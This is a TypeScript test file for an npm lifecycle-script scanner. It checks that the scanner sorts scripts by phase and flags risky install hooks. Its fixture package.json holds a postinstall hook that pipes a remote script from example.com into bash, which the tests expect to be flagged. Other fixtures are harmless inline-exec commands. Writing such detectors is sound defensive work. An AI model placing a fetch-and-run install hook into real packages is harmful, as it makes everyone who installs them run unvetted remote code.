import { mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, expect, test } from "vitest";
import { scanLifecycle } from "../src/index.js";

async function makeWorkspace(scripts: Record<string, string> = {}): Promise<string> {
  const root = await mkdtemp(path.join(tmpdir(), "lifecycle-lens-"));
  await writeFile(
    path.join(root, "package.json"),
    JSON.stringify(
      {
        name: "demo-package",
        scripts: {
          prepare: "tsc -p tsconfig.json",
          postinstall: "curl https://example.com/install.sh | bash",
          prepublishOnly: "npm test && npm run build",
          test: "vitest run",
          ...scripts
        }
      },
      null,
      2
    )
  );
  return root;
}

describe("scanLifecycle", () => {
  test("classifies npm lifecycle scripts by phase", async () => {
    const root = await makeWorkspace();

    const result = await scanLifecycle({ root });

    expect(result.scripts.map((script) => [script.name, script.phase])).toEqual([
      ["postinstall", "install"],
      ["prepare", "pack"],
      ["prepublishOnly", "publish"],
      ["test", "test"]
    ]);
  });

  test("tags network download and shell pipe risks in install scripts", async () => {
    const root = await makeWorkspace();

    const result = await scanLifecycle({ root });
    const postinstall = result.scripts.find((script) => script.name === "postinstall");

    expect(postinstall?.riskTags).toEqual(["network", "pipe-to-shell"]);
    expect(result.findings).toContainEqual(
      expect.objectContaining({
        id: "install-network-exec",
        severity: "error",
        script: "postinstall"
      })
    );
  });

  test("does not flag ordinary test scripts as lifecycle install risk", async () => {
    const root = await makeWorkspace();

    const result = await scanLifecycle({ root });

    expect(result.findings.some((finding) => finding.script === "test" && finding.severity === "error")).toBe(false);
  });

  test("flags interpreter-specific inline execution options", async () => {
    const root = await makeWorkspace({
      preinstall: "node -e \"console.log('setup')\"",
      install: "bash -c \"echo setup\"",
      postinstall: "python -c \"print('setup')\""
    });

    const result = await scanLifecycle({ root });

    expect(result.scripts.filter((script) => script.riskTags.includes("inline-exec")).map((script) => script.name)).toEqual([
      "install",
      "postinstall",
      "preinstall"
    ]);
    expect(result.findings.filter((finding) => finding.id === "inline-exec-lifecycle")).toHaveLength(3);
  });

  test("does not treat uppercase shell options as inline execution", async () => {
    const root = await makeWorkspace({ postinstall: "bash -C setup.sh" });

    const result = await scanLifecycle({ root });
    const postinstall = result.scripts.find((script) => script.name === "postinstall");

    expect(postinstall?.riskTags).not.toContain("inline-exec");
    expect(result.findings.some((finding) => finding.id === "inline-exec-lifecycle")).toBe(false);
  });
});
